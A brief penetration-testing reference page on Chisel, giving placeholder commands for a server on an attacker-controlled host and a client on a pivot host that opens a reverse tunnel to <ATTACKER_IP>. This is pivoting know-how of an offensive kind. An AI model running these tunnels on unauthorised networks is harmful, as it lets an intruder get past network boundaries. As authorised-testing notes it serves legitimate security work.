# Chisel

Back to [Forwarding](README.md)

Chisel creates TCP tunnels over HTTP. Keep the server and client versions aligned.

## Server

On the attacker-controlled host:

```bash
chisel server -p <LISTEN_PORT> --reverse
```

## Client

On the pivot host:

```bash
chisel client <ATTACKER_IP>:<LISTEN_PORT> R:<LOCAL_PORT>:<TARGET_HOST>:<TARGET_PORT>
```

## Notes

* `R:` creates a reverse tunnel from the client to the server.
* Use only the tunnel direction required for the task.
* Record the listener and close it during cleanup.
